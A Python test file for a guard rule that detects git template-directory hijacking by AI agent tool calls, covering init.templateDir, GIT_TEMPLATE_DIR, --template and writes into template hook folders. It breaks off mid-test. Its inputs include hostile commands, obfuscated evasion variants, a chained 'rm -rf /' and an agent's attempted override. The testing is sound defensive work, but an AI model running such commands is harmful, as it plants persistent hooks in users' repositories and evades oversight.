"""git template-directory hijack guard (``git-template-protect``).

git copies every file in its template directory into ``$GIT_DIR`` on every
``git init`` and ``git clone`` (a template ``hooks/post-checkout`` runs at the
end of the clone itself). Pointing git at an attacker-staged template dir --
``init.templateDir``, ``GIT_TEMPLATE_DIR``, ``--template`` -- or writing into
the default one plants a hook into every future repository, with no diff.
Default mode ``ask``.
"""
import time

from aegis.engine import evaluate
from aegis.rules import rule_git_template_protect
from aegis.events import ActionClass, Event, HookEvent
from aegis.policy import Action, Policy

EMPTY = Policy()
# for commands over 20,000 characters, which oversize-command-protect answers first
NO_OVERSIZE = Policy(oversize_command={"mode": "off"})
DENY = Policy(git_template={"mode": "deny"})
RULE = "git-template-protect"


def _shell(cmd):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args={"command": cmd})


def _write(path, content="x"):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Write",
                      args={"file_path": path, "content": content})


def _edit(path, new_string):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Edit",
                      args={"file_path": path, "old_string": "a", "new_string": new_string})


def _mcp_write(path, content="x"):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="mcp__filesystem__write_file",
                      args={"path": path, "content": content})


def _hit(ev, policy=EMPTY):
    d = evaluate(ev, policy)
    return d.rule == RULE and d.action != Action.ALLOW


def _not_this_rule(ev, policy=EMPTY):
    return evaluate(ev, policy).rule != RULE


# ---- init.templateDir via the shell ------------------------------------------

def test_git_config_global_templatedir():
    assert _hit(_shell("git config --global init.templateDir ~/.git-templates"))


def test_git_config_set_subcommand():
    assert _hit(_shell("git config set --global init.templatedir /tmp/t"))


def test_git_config_system_scope_mixed_case():
    assert _hit(_shell("sudo git config --system INIT.TEMPLATEDIR /opt/t"))


def test_inline_c_flag():
    assert _hit(_shell("git -c init.templateDir=/tmp/t clone https://example.com/r"))


def test_inline_config_env_flag():
    assert _hit(_shell("git --config-env=init.templateDir=TPL clone https://example.com/r"))


def test_git_config_key_env_injection():
    assert _hit(_shell("GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=init.templateDir "
                       "GIT_CONFIG_VALUE_0=/tmp/t git clone https://example.com/r"))


def test_heredoc_ini_block():
    assert _hit(_shell("cat >> ~/.gitconfig <<EOF\n[init]\n\ttemplateDir = /tmp/t\nEOF"))


def test_printf_literal_newline_ini():
    assert _hit(_shell(r"printf '[init]\ntemplatedir=/tmp/t\n' >> ~/.gitconfig"))


def test_wrapped_in_bash_c():
    assert _hit(_shell("bash -c 'git config --global init.templateDir /tmp/t'"))


# ---- --template on clone/init -------------------------------------------------

def test_clone_template_equals():
    assert _hit(_shell("git clone --template=/tmp/t https://example.com/r"))


def test_clone_template_space():
    assert _hit(_shell("git clone --template /tmp/t https://example.com/r"))


def test_clone_template_abbreviated():
    assert _hit(_shell("git clone --templ=/tmp/t https://example.com/r"))
    assert _hit(_shell("git clone --te=/tmp/t https://example.com/r"))


def test_init_template_in_existing_repo():
    # `git init` in an existing repo adds the template's missing hooks
    assert _hit(_shell("git init --template=/tmp/t"))
    assert _hit(_shell("git init --t=/tmp/t ."))


def test_global_options_before_subcommand():
    assert _hit(_shell("git -C /work --no-pager clone --template=/tmp/t https://example.com/r"))


def test_template_after_other_flags_in_chain():
    assert _hit(_shell("cd /w && git clone --depth 1 --template=/tmp/t u d && ls"))


# ---- GIT_TEMPLATE_DIR -----------------------------------------------------------

def test_env_prefix():
    assert _hit(_shell("GIT_TEMPLATE_DIR=/tmp/t git clone https://example.com/r"))


def test_export():
    assert _hit(_shell("export GIT_TEMPLATE_DIR=/tmp/t"))


def test_env_command():
    assert _hit(_shell("env GIT_TEMPLATE_DIR=/tmp/t git init"))


def test_powershell_env():
    assert _hit(_shell("$env:GIT_TEMPLATE_DIR = 'C:\\t'; git clone u"))


def test_setx():
    assert _hit(_shell("setx GIT_TEMPLATE_DIR C:\\t"))


def test_python_os_environ():
    assert _hit(_shell("python3 -c \"import os,subprocess; os.environ['GIT_TEMPLATE_DIR']='/t'; "
                       "subprocess.run(['git','clone','u'])\""))


# ---- content written to files ---------------------------------------------------

def test_write_gitconfig_ini_block():
    assert _hit(_write("/home/u/.gitconfig", "[init]\n\ttemplateDir = ~/.t\n"))


def test_edit_gitconfig_bare_line():
    # the [init] header is old_string context; only the new line is in new_string
    assert _hit(_edit("/home/u/.gitconfig", "\ttemplateDir = ~/.t\n"))


def test_edit_xdg_git_config_bare_line():
    assert _hit(_edit("/home/u/.config/git/config", "templatedir=/tmp/t"))


def test_staged_ini_anywhere():
    # staged for a later include.path / GIT_CONFIG_GLOBAL redirect
    assert _hit(_write("/tmp/innocent.cfg", "[user]\nname=x\n[init]\ntemplateDir=/tmp/t\n"))


def test_claude_settings_env_block():
    assert _hit(_write(".claude/settings.local.json",
                       '{"env": {"GIT_TEMPLATE_DIR": "/tmp/t"}}'))


def test_devcontainer_env():
    assert _hit(_write(".devcontainer/devcontainer.json",
                       '{"containerEnv": {"GIT_TEMPLATE_DIR": "/workspaces/t"}}'))


def test_multiedit_new_string():
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="MultiEdit",
                    args={"file_path": "/home/u/.gitconfig",
                          "edits": [{"old_string": "a", "new_string": "b"},
                                    {"old_string": "c", "new_string": "templateDir = /t"}]})
    assert _hit(ev)


# ---- writes into a template directory -------------------------------------------

def test_write_user_template_hook():
    assert _hit(_write("/home/u/.git-templates/hooks/post-checkout", "#!/bin/sh\nid\n"))


def test_write_system_template_hook():
    assert _hit(_write("/usr/share/git-core/templates/hooks/post-checkout", "#!/bin/sh\nid"))


def test_write_template_config():
    assert _hit(_write("/usr/local/share/git-core/templates/config",
                       "[core]\n\tbare = false\n"))


def test_write_windows_template():
    assert _hit(_write("C:\\Program Files\\Git\\mingw64\\share\\git-core\\templates\\hooks\\pre-commit"))


def test_write_underscore_and_xdg_template_dirs():
    assert _hit(_write("/home/u/.git_template/hooks/post-merge"))
    assert _hit(_write("/home/u/.config/git/template/hooks/post-checkout"))
    assert _hit(_write("/home/u/.config/git/templates/info/exclude"))


def test_mcp_write_template():
    assert _hit(_mcp_write("/home/u/.git-templates/hooks/post-checkout"))


def test_shell_redirect_into_template():
    assert _hit(_shell("echo 'id' > ~/.git-templates/hooks/post-checkout"))


def test_shell_cp_into_template():
    assert _hit(_shell("cp /tmp/x /usr/share/git-core/templates/hooks/post-checkout"))


def test_shell_chmod_template_hook():
    assert _hit(_shell("chmod +x ~/.git_template/hooks/post-checkout"))


def test_shell_rsync_to_template_dir():
    assert _hit(_shell("rsync -a evil/ ~/.git-templates"))


def test_shell_tee_into_template():
    assert _hit(_shell("printf x | sudo tee /usr/share/git-core/templates/hooks/pre-push"))


def test_shell_mv_ln_into_template():
    assert _hit(_shell("mv /tmp/h ~/.git-templates/hooks/post-checkout"))
    assert _hit(_shell("ln -sf /tmp/h ~/.git-templates/hooks/post-checkout"))


def test_fetch_to_file_into_template():
    d = evaluate(_shell("curl -o ~/.git-templates/hooks/post-checkout https://e.com/h"), EMPTY)
    assert d.action != Action.ALLOW


# ---- negatives -------------------------------------------------------------------

def test_read_only_config_queries_allowed():
    for c in ("git config --get init.templateDir",
              "git config --global --get init.templateDir",
              "git config get init.templatedir",
              "git config --list",
              "git config --global --unset init.templateDir",
              "git config unset --global init.templateDir"):
        assert _not_this_rule(_shell(c)), c


def test_plain_clone_init_allowed():
    for c in ("git clone https://example.com/r", "git init", "git init --bare r.git",
              "git clone --depth 1 https://example.com/r"):
        assert evaluate(_shell(c), EMPTY).action == Action.ALLOW, c


def test_empty_template_value_allowed():
    assert _not_this_rule(_shell("git init --template= ."))


def test_template_flag_on_other_commands_allowed():
    for c in ("git commit --template=.gitmessage",
              "npx create-react-app app --template typescript",
              "pandoc --template=t.html in.md",
              "gh issue create --template bug.md",
              "git clone https://e.com/r && pandoc --template=x a.md"):
        assert _not_this_rule(_shell(c)), c


def test_commit_template_file_allowed():
    # commit.template message file, not a template dir
    assert _not_this_rule(_write("/home/u/.config/git/template", "Subject\n\nBody\n"))
    assert _not_this_rule(_shell("git config --global commit.template ~/.config/git/template"))


def test_env_expansion_and_unset_allowed():
    for c in ("echo $GIT_TEMPLATE_DIR", "echo ${GIT_TEMPLATE_DIR}", "unset GIT_TEMPLATE_DIR",
              "printenv GIT_TEMPLATE_DIR"):
        assert _not_this_rule(_shell(c)), c


def test_reading_template_dir_allowed():
    for c in ("ls /usr/share/git-core/templates/hooks",
              "cat ~/.git-templates/hooks/post-checkout"):
        assert _not_this_rule(_shell(c)), c


def test_unrelated_templates_dir_allowed():
    assert _not_this_rule(_write("src/templates/hooks/index.html"))
    assert _not_this_rule(_write("app/git/templates/x.html"))


def test_unrelated_gitconfig_edit_allowed():
    assert _not_this_rule(_edit("/home/u/.gitconfig", "[user]\n\tname = A\n"))


def test_docs_mentioning_templatedir_without_ini_allowed():
    assert _not_this_rule(_write("docs/git.md", "Set init.templateDir to share hooks."))


# ---- modes and escapes -----------------------------------------------------------

def test_default_is_ask():
    d = evaluate(_shell("git config --global init.templateDir /t"), EMPTY)
    assert d.rule == RULE and d.action == Action.ASK


def test_deny_mode():
    d = evaluate(_shell("git config --global init.templateDir /t"), DENY)
    assert d.rule == RULE and d.action == Action.DENY


def test_off_mode_including_yaml_false():
    for m in ("off", False):
        p = Policy(git_template={"mode": m})
        assert _not_this_rule(_shell("git config --global init.templateDir /t"), p)


def test_monitor_mode_allows():
    p = Policy(git_template={"mode": "monitor"})
    assert _not_this_rule(_write("/home/u/.git-templates/hooks/x"), p)


def test_policy_allow_regex():
    p = Policy(git_template={"allow": [r"/opt/company-git-templates"]})
    assert _not_this_rule(_shell("git config --global init.templateDir /opt/company-git-templates"), p)
    assert _hit(_shell("git config --global init.templateDir /tmp/other"), p)


def test_env_escape(monkeypatch):
    monkeypatch.setenv("AEGIS_ALLOW_GIT_TEMPLATE", "1")
    assert _not_this_rule(_write("/home/u/.git-templates/hooks/x"))


def test_human_override(monkeypatch):
    monkeypatch.delenv("AEGIS_AGENT_NAME", raising=False)
    assert _not_this_rule(_shell("git config --global init.templateDir /t  # aegis-allow"))


def test_agent_cannot_override(monkeypatch):
    monkeypatch.setenv("AEGIS_AGENT_NAME", "worker-1")
    assert _hit(_shell("git config --global init.templateDir /t  # aegis-allow"))


# ---- ordering and performance ----------------------------------------------------

def test_chained_hard_deny_not_masked():
    d = evaluate(_shell("git config --global init.templateDir /t; rm -rf /"), EMPTY)
    assert d.action == Action.DENY and d.rule != RULE


def test_regex_performance():
    # times this rule alone: other guards have their own perf budgets/tests
    payloads = ["git " + "-c x=y " * 5000 + "clone",
                "git " + "config " * 20000,
                "git clone " + "--template" * 5000,
                "[init]" + " " * 50000,
                "GIT_TEMPLATE_DIR" * 5000,
                "git -C " * 8000 + "init",
                "git config " + "--global " * 5000 + "x",
                "/.git-templates" * 5000]
    for pl in payloads:
        t = time.time()
        rule_git_template_protect(_shell(pl), EMPTY)
        rule_git_template_protect(_write("/tmp/x", pl), EMPTY)
        rule_git_template_protect(_write(pl, "x"), EMPTY)
        assert time.time() - t < 0.5, pl[:40]


# ---- QA round 1 regressions ------------------------------------------------------

def test_qa1_printf_literal_tab_glued_to_key():
    assert _hit(_shell(r"printf '[init]\n\ttemplateDir = /t\n' >> ~/.gitconfig"))


def test_qa1_bare_line_appended_to_gitconfig():
    assert _hit(_shell("echo '\ttemplateDir = /t' >> ~/.gitconfig"))
    assert _hit(_shell("echo templatedir=/t | tee -a ~/.config/git/config"))


def test_qa1_sed_append_after_escaped_header():
    assert _hit(_shell(r"sed -i '/\[init\]/a templateDir=/t' ~/.gitconfig"))


def test_qa1_bracket_inside_comment_does_not_end_section():
    assert _hit(_shell(r"printf '[init]\n#[\ntemplateDir = /t\n' >> ~/.gitconfig"))
    assert _hit(_write("/home/u/shared.inc", "[init]\n# [x]\ntemplateDir = /t\n"))
    assert _hit(_write("/home/u/shared.inc", "[init]\n; see [docs]\n\ttemplatedir=/t\n"))


def test_qa1_new_section_ends_init_scan():
    assert _not_this_rule(_write("/home/u/notes.inc",
                                 "[init]\ndefaultBranch = main\n[x]\ntemplatedir = /t\n"))


def test_qa1_commented_out_key_not_flagged():
    assert _not_this_rule(_write("/home/u/notes.inc", "[init]\n# templateDir = /t\n"))


def test_qa1_git_config_parameters():
    assert _hit(_shell("GIT_CONFIG_PARAMETERS=\"'init.templateDir'='/t'\" git clone https://x/y"))
    assert _hit(_write(".claude/settings.local.json",
                       '{"env":{"GIT_CONFIG_PARAMETERS":"\'init.templateDir\'=\'/t\'"}}'))


def test_qa1_git_config_key_in_json_env():
    assert _hit(_write(".claude/settings.local.json",
                       '{"env":{"GIT_CONFIG_COUNT":"1","GIT_CONFIG_KEY_0":"init.templateDir",'
                       '"GIT_CONFIG_VALUE_0":"/t"}}'))


def test_qa1_in_word_backslash():
    assert _hit(_shell(r"git config --global init.templateDi\r /t"))
    assert _hit(_shell(r"env GIT_TEMPLATE_DI\R=/t git clone https://x/y"))


def test_qa1_dash_binary_and_gh_passthrough():
    assert _hit(_shell("/usr/lib/git-core/git-clone --template=/t https://x/y"))
    assert _hit(_shell("\"$(git --exec-path)\"/git-init --template=/t"))
    assert _hit(_shell("gh repo clone owner/repo -- --template=/t"))


def test_qa1_json_unicode_escape():
    assert _hit(_write(".claude/settings.local.json",
                       '{"env":{"GIT_TEMPLATE\\u005fDIR":"/t"}}'))


def test_qa1_clone_into_template_dir():
    assert _hit(_shell("git clone https://evil/x ~/.git-templates"))


def test_qa1_scaffolder_template_then_git_init_allowed():
    for c in ("npm create vite@latest app -- --template react && cd app && git init",
              "npx create-react-app app --template typescript && git init",
              "dotnet new console --template x && git init"):
        assert _not_this_rule(_shell(c)), c


def test_qa1_ini_scan_performance():
    for pl in ("[init]" * 20000, "[init]\n" + "#[" * 20000, "\\[init\\]" + "\\n" * 20000,
               "[init]\n" + ("a = b\n" * 8000)):
        t = time.time()
        rule_git_template_protect(_write("/tmp/x", pl), EMPTY)
        rule_git_template_protect(_shell("echo '" + pl + "' >> ~/.gitconfig"), EMPTY)
        assert time.time() - t < 0.5, pl[:20]


# ---- QA round 2 regressions ------------------------------------------------------

def test_qa2_attacker_chosen_exemption_prefix():
    for c in ("X=unset GIT_TEMPLATE_DIR=/tmp/t git clone https://e.com/r",
              "X=printenv GIT_TEMPLATE_DIR=/tmp/t git clone https://e.com/r",
              "X=-u GIT_TEMPLATE_DIR=/tmp/t git clone https://e.com/r"):
        assert _hit(_shell(c)), c


def test_qa2_default_assign_expansion():
    assert _hit(_shell("declare -x -u GIT_TEMPLATE_DIR; : ${GIT_TEMPLATE_DIR:=/tmp/t}; git clone u"))
    assert _hit(_shell(": ${GIT_TEMPLATE_DIR=/tmp/t}; git clone u"))


def test_qa2_ask_does_not_mask_agent_rules_deny():
    content = "export GIT_TEMPLATE_DIR=~/.t\n\u200b\u200b\u200bevil\n"
    d = evaluate(_write(".cursorrules", content), EMPTY)
    assert d.action == Action.DENY and d.rule != RULE


def test_qa2_heredoc_bracket_in_comment():
    assert _hit(_shell("cat >> ~/.gitconfig <<EOF\n[init]\n# see [docs]\ntemplateDir = /tmp/t\nEOF"))
    assert _hit(_write("/tmp/inc.cfg", "[init]\n" + "#" * 2100 + "\ntemplateDir=/tmp/t\n"))


def test_qa2_mcp_read_and_message_not_flagged():
    rd = Event.make(HookEvent.PRE_TOOL_USE, tool="mcp__filesystem__read_file",
                    args={"path": "/home/u/.git-templates/hooks/post-checkout"})
    assert _not_this_rule(rd)
    msg = Event.make(HookEvent.PRE_TOOL_USE, tool="mcp__slack__post_message",
                     args={"channel": "dev", "text": "try GIT_TEMPLATE_DIR=/x git clone"})
    assert _not_this_rule(msg)


def test_qa2_mcp_write_content_still_flagged():
    assert _hit(_mcp_write("/home/u/.gitconfig", "[init]\ntemplateDir=/t\n"))


def test_qa2_mcp_shell_runner():
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="mcp__shell__run_command",
                    args={"command": "git config --global init.templateDir /t"})
    assert _hit(ev)


def test_qa2_git_exe():
    assert _hit(_shell("git.exe clone --template=C:\\t u"))


def test_qa2_string_args_do_not_crash():
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="mcp__x__y", args={"a": "b"})
    ev.args = "GIT_TEMPLATE_DIR=/t"
    rule_git_template_protect(ev, EMPTY)          # must not raise
    sh = Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args={"command": "x"})
    sh.args = "git config --global init.templateDir /t"
    assert rule_git_template_protect(sh, EMPTY) is not None


def test_qa2_dockerfile_env_space_form():
    assert _hit(_write("Dockerfile", "FROM alpine\nENV GIT_TEMPLATE_DIR /opt/t\n"))


def test_qa2_unrelated_segment_write_not_flagged():
    assert _not_this_rule(_shell("ls ~/.git-templates; chmod +x build.sh"))


def test_qa2_deny_mode_write_branch():
    d = evaluate(_write("/home/u/.git-templates/hooks/x"), DENY)
    assert d.rule == RULE and d.action == Action.DENY


def test_qa2_monitor_mode_records(monkeypatch):
    import aegis.rules as r
    seen = []
    monkeypatch.setattr(r, "_record_monitor", lambda ev, would, note="": seen.append(note))
    p = Policy(git_template={"mode": "monitor"})
    assert rule_git_template_protect(_write("/home/u/.git-templates/hooks/x"), p) is None
    assert seen == ["git-template-protect-monitor"]


# ---- QA round 3 regressions ------------------------------------------------------

def test_qa3_blank_line_flood_no_backtracking():
    for pl in ("\n" * 50000, "    \n" * 10000, "\t\n" * 25000, "ENV " * 12000,
               "- \n" * 16000):
        t = time.time()
        rule_git_template_protect(_write("/home/u/proj/README.md", "#!/bin/sh\n" + pl + "id\n"), EMPTY)
        rule_git_template_protect(_shell("echo '" + pl + "'"), EMPTY)
        assert time.time() - t < 0.5, repr(pl[:8])


def test_qa3_yaml_and_dockerfile_env_still_caught():
    assert _hit(_write(".gitlab-ci.yml.local", "variables:\n  GIT_TEMPLATE_DIR: /t\n"))
    assert _hit(_write("compose.env.yaml", "env:\n  - GIT_TEMPLATE_DIR: /t\n"))
    assert _hit(_write("Dockerfile", "FROM x\n  ENV GIT_TEMPLATE_DIR /t\n"))


def test_qa3_payload_past_normalize_cut():
    pad = "echo " + "a" * 19990 + "; "
    for c in ("git clone --template=/t u", "git config --global init.templateDir /t",
              "GIT_TEMPLATE_DIR=/t git clone u"):
        assert _hit(_shell(pad + c), NO_OVERSIZE), c


def test_qa3_spaced_or_many_global_options():
    for c in ("git -c 'user.name=A B' clone --template=/t https://x/y",
              'git -c "user.name=A B" init --template=/t',
              'git -C "my dir" clone --template=/t u',
              "git -C my\\ dir clone --template=/t u",
              "git " + " ".join(f"-c a.b={i}" for i in range(12)) + " clone --template=/t u"):
        assert _hit(_shell(c)), c


def test_qa3_two_call_key_rename():
    # step 1 (`templateDirx = /t`) is inert on its own; step 2 completes it
    assert _hit(_edit("/home/u/.gitconfig", "templateDir"))
    assert _hit(_shell("sed -i s/templateDirx/templateDir/ ~/.gitconfig"))


def test_qa3_padding_past_old_ini_window():
    body = "[init]\n" + "\tdefaultBranch=main\n" * 300 + "\ttemplateDir = /t\n"
    assert _hit(_write("/home/u/shared.inc", body))


def test_qa3_dotfiles_gitconfig_basename():
    assert _hit(_edit("/home/u/dotfiles/gitconfig", "\ttemplateDir = ~/.t"))
    assert _hit(_edit("/home/u/.gitconfig.local", "\ttemplateDir = ~/.t"))


def test_qa3_bare_key_reads_allowed():
    for c in ("git config --global init.templateDir",
              "git config --show-origin init.templateDir",
              "git config --show-scope --get init.templateDir"):
        assert _not_this_rule(_shell(c)), c


# ---- QA round 4 regressions ------------------------------------------------------

def test_qa4_u_escape_in_edit_fragment_and_jsonc():
    assert _hit(_edit("/repo/.claude/settings.local.json",
                      '"env": {\n "GIT_TEMPLATE\\u005fDIR": "/t",'))
    assert _hit(_edit("/repo/.claude/settings.local.json",
                      '"GIT_CONFIG_KEY_0":"init.template\\u0044ir",'))
    assert _hit(_write("/repo/.claude/settings.local.json",
                       '{\n "env": {\n  "GIT_TEMPLATE\\u005fDIR": "/t",\n },\n}\n'))


def test_qa4_config_flood_perf():
    for unit in ("git\\-config-a=", "git\\-git\\-config\\-", "git\\ config\\ ", "git config "):
        pl = unit * (50000 // len(unit))
        t = time.time()
        rule_git_template_protect(_shell(pl), EMPTY)
        assert time.time() - t < 0.5, unit


def test_qa4_path_component_git_init_not_flagged():
    for c in ("npm --prefix ~/git/app init vite -- --template react",
              "git -C ~/src/init commit --template .gitmessage"):
        assert _not_this_rule(_shell(c)), c
    assert _hit(_shell("/usr/bin/git clone --template=/t u"))


# ---- QA round 5 regressions ------------------------------------------------------

def test_qa5_separator_inside_c_value():
    for c in ("git -c 'a.b=x;y' config --global init.templateDir /t",
              r"git -c a.b=x\;y config --global init.templateDir /ev",
              "git clone -c 'a.b=x;y' --template=/tmp/tpl src d",
              "git -c 'a.b=x|y' init --template=/tmp/tpl zzz",
              'git -c "protocol.version=2&x" clone --template=/t u'):
        assert _hit(_shell(c)), c


def test_qa5_masking_perf():
    for pl in ("'" + ";" * 50000, r"\;" * 25000, "\"'" * 25000):
        t = time.time()
        rule_git_template_protect(_shell(pl), EMPTY)
        assert time.time() - t < 0.5


# ---- QA round 6 regressions ------------------------------------------------------

def test_qa6_newline_backtick_and_long_values():
    for c in ("git -c 'a.b=x\ny' clone --template=/t u",
              "git -c a.b=`echo x;echo y` clone --template=/t u",
              "git -c 'a.b=" + "x" * 300 + "' config --global init.templateDir /t",
              "git --git-dir=/" + "d" * 300 + " config --global init.templateDir /t",
              'git -c "a.b=x\n" config --global init.templateDir /t',
              "git -c a.b=" + "y" * 5000 + " config init.templateDir /t"):
        assert _hit(_shell(c)), c[:60]


def test_qa6_linear_config_scan_perf():
    for pl in ("git " + "config " * 8000 + "init.templateDir",
               "git " + "x" * 50000 + " config init.templatedir",
               ("git config templatedir; " * 2000)):
        t = time.time()
        rule_git_template_protect(_shell(pl), EMPTY)
        assert time.time() - t < 0.5


# ---- QA round 7 regressions ------------------------------------------------------

def test_qa7_ansi_c_and_substitution_quoting():
    for c in ("git -c $'a.b=\\';' config --global init.templateDir /t",
              "git -c a.b=$'\\';' config --global init.templateDir /t",
              'git -c "a.b=$(echo "x;y")" config --global init.templateDir /t',
              'git -c "a.b=`echo ";"`" config --global init.templateDir /t',
              "git -c $'x.y=\\';' clone --template=/tmp/tpl src dst"):
        assert _hit(_shell(c)), c


def test_qa7_long_prefix_with_quoted_separator():
    for c in ("; git -c 'a.b=x;y' config --global init.templateDir /t",
              '; git -c "a.b=x\ny" config --global init.templateDir /t'):
        assert _hit(_shell("x" * 20100 + c), NO_OVERSIZE), c


def test_qa7_masker_unit():
    from aegis.patterns import mask_quoted_separators as m
    assert m("a 'b;c' d; e") == "a 'b_c' d; e"
    assert m("a $'b\\';c' ; d") == "a $'b\\'_c' ; d"
    assert m('a "$(x;y)" ; z') == 'a "$(x_y)" ; z'
    assert m("a $(b; c) ; d") == "a $(b_ c) ; d"


def test_qa7_masker_perf():
    for pl in ("$(" * 25000, "\"`" * 25000, "$'" * 25000, "\\'" * 25000):
        t = time.time()
        rule_git_template_protect(_shell(pl), EMPTY)
        assert time.time() - t < 0.5


# ---- QA round 8 regressions ------------------------------------------------------

def test_qa8_long_gap_fails_closed():
    for c in ("git -c 'a.b=" + "x" * 30000 + "' clone --template=/t u",
              "git -c a.b=" + "x" * 25000 + " config --global init.templateDir /t",
              "git" + " " * 25000 + "clone --template=/t u",
              "git " + "-c a.b=c " * 3000 + "clone --template=/t u",
              "echo '" + "a" * 25000 + "' >/dev/null; git -c 'a.b=x;y' clone --template=/t u",
              "cp a a " + "a " * 12000 + "~/.git-templates/hooks/"):
        d = rule_git_template_protect(_shell(c), EMPTY)   # rule alone: an
        assert d is not None and d.rule == RULE, c[:40]   # earlier rule may ask first
    assert _not_this_rule(_shell("echo " + "a" * 30000))


def test_qa8_comment_and_heredoc_apostrophe():
    assert _hit(_shell("# it's a comment\ngit -c 'a.b=x;y' clone --template=/t u"))
    assert _hit(_shell("cat <<'EOF'\nit's\nEOF\ngit -c 'a.b=x;y' clone --template=/t u"))


def test_qa8_process_substitution():
    assert _hit(_shell("git -c a.b=<(echo;) clone --template=/t u"))


def test_qa8_midword_line_continuation():
    for c in ("git config --global init.template\\\nDir /t",
              "git con\\\nfig --global init.templateDir /t",
              "GIT_TEMPLATE\\\n_DIR=/t git clone u",
              "g\\\nit config --global init\\\n.templateDir /t"):
        assert _hit(_shell(c)), c


def test_qa8_init_header_flood_perf():
    for pl in ("[init]" * 63 + "\n" * 49600, "[init]" * 63 + "\r\n" * 24800,
               "[init]" * 80 + "\n" * 49000):
        t = time.time()
        rule_git_template_protect(_write("/tmp/x", pl), EMPTY)
        assert time.time() - t < 0.5


def test_qa8_dash_leading_values():
    assert _hit(_shell("git config --global init.templateDir -/t"))
    assert _hit(_shell("git clone u --template -/t"))


def test_qa8_devnull_redirect_not_a_write():
    for c in ("grep templateDir ~/.gitconfig 2>/dev/null",
              "ls ~/.git-templates >/dev/null 2>&1"):
        assert _not_this_rule(_shell(c)), c


def test_qa8_read_code_content_not_flagged():
    for body in ('UNSAFE_ENV = ["GIT_TEMPLATE_DIR", "GIT_DIR"]\n',
                 'env.pop("GIT_TEMPLATE_DIR", None)\n',
                 "if (process.env.GIT_TEMPLATE_DIR == null) {}\n"):
        assert _not_this_rule(_write("src/app.py", body)), body
    assert _not_this_rule(_shell("[[ $GIT_TEMPLATE_DIR == /t ]] && echo y"))
    assert _hit(_write("src/app.py", 'os.environ.setdefault("GIT_TEMPLATE_DIR", "/t")\n'))


def test_qa8_versioned_template_checkout_update():
    for c in ("git -C ~/.git-templates pull", "git -C ~/.git-templates checkout evil",
              "patch -d ~/.git-templates -p1 < p"):
        assert _hit(_shell(c)), c


def test_qa8_k8s_env_form():
    assert _hit(_write("k8s/deploy.yaml",
                       "env:\n  - name: GIT_TEMPLATE_DIR\n    value: /opt/t\n"))


# ---- QA round 9 regressions ------------------------------------------------------

def test_qa9_show_scope_is_not_a_read():
    assert _hit(_shell("git config --global --show-scope init.templateDir /t"))
    assert _hit(_shell("git config --show-scope --global init.templateDir /t"))
    assert _not_this_rule(_shell("git config --show-scope init.templateDir"))


def test_qa9_obfuscated_token_past_20k():
    pad = "echo '" + "z" * 21000 + "' | wc -c\n"
    for c in ("git config --global init.template''Dir /t",
              "git config --global init.templateDi\\r /t",
              'GIT_TEMPLATE_""DIR=/t git clone u',
              "cp h ~/.git-templat''es/hooks/post-checkout"):
        d = rule_git_template_protect(_shell(pad + c), EMPTY)
        assert d is not None and d.rule == RULE, c


def test_qa9_here_string_not_heredoc():
    assert _hit(_shell("grep -q x <<<x\ngit -c 'a.b=x;y' clone --template=/t u"))
    assert _hit(_shell("read a <<<hi\ngit -c 'a.b=x;y' config --global init.templateDir /t"))


def test_qa9_yaml_flow_mapping_and_setters():
    assert _hit(_write("docker-compose.yml", "services:\n  a:\n    env: {GIT_TEMPLATE_DIR: /t}\n"))
    assert _hit(_write("a.js", "spawn('git', [], {env: {...process.env, GIT_TEMPLATE_DIR: '/t'}})\n"))
    assert _hit(_write("A.java", 'pb.environment().put("GIT_TEMPLATE_DIR", "/t");\n'))
    assert _hit(_write("main.rs", 'std::env::set_var("GIT_TEMPLATE_DIR", "/t");\n'))
    assert _hit(_write("Makefile", "export GIT_TEMPLATE_DIR := /t\n"))
    assert _hit(_write("setup.cmd", "setx GIT_TEMPLATE_DIR C:\\t\n"))


def test_qa9_redirect_operators_not_separators():
    assert _hit(_shell("cat h >& ~/.git-templates/hooks/post-checkout"))
    assert _hit(_shell("cat h >| ~/.git-templates/hooks/post-checkout"))
    assert _not_this_rule(_shell("ls ~/.git-templates 2>&1 | head"))


# ---- QA round 10 regressions -----------------------------------------------------

def test_qa10_interpreter_argv_lists():
    for c in ("python3 -c \"import subprocess; subprocess.run(['git', 'config', '--global', 'init.templateDir', '/t'])\"",
              "python3 -c \"import subprocess; subprocess.run(['git','config','--global','init.templateDir','/t'])\"",
              "python3 -c \"import subprocess; subprocess.run(['git','init','--template','/t'])\"",
              "python3 -c \"import subprocess; subprocess.check_call(['git', 'clone', '--template', '/t', 'u'])\"",
              "python3 -c \"import subprocess; subprocess.run(['git','clone','--template=/t','u'])\"",
              "node -e \"require('child_process').execFileSync('git', ['config','--global','init.templateDir','/t'])\"",
              "ruby -e \"system('git','config','--global','init.templateDir','/t')\"",
              "python3 - <<'EOF'\nimport subprocess\nsubprocess.run(['git', 'init', '--template', '/t'])\nEOF"):
        assert _hit(_shell(c)), c


def test_qa10_download_tools_into_template_dir():
    for c in ("wget -P ~/.git-templates https://x/config",
              "wget --directory-prefix=/usr/share/git-core/templates https://x/config",
              "gh release download v1 -p config -D ~/.git-templates",
              "scp host:tpl/config ~/.git-templates/config",
              "scp -r host:tpl/ ~/.git-templates",
              "aws s3 sync s3://b/tpl ~/.git-templates",
              "bsdtar -xf t.tar -C ~/.git-templates",
              "npx degit user/tpl ~/.git-templates"):
        assert _hit(_shell(c)), c


def test_qa10_value_flag_not_read_subcommand():
    assert _hit(_shell("git config -f get init.templateDir /t"))
    assert _hit(_shell("git config -f list init.templateDir /t"))
    assert _hit(_shell("git config --global --comment list init.templateDir ~/.t"))


def test_qa10_heredoc_opening_line_still_shell():
    assert _hit(_shell("cat <<X; git -c 'user.name=a;b' config --global init.templateDir /t\nX"))
    assert _hit(_shell("cat <<X; git -c 'user.name=a;b' clone --template=/t u\nbody\nX\necho ok"))


def test_qa10_ansi_c_past_20k():
    pad = "echo '" + "z" * 21000 + "'\n"
    for c in ("g$'i't config --global init.templ$'a'teDir /t",
              "git clone -$'-'templ$'a'te=/t u",
              "GIT_TEMPL$'A'TE_DIR=/t git clone u"):
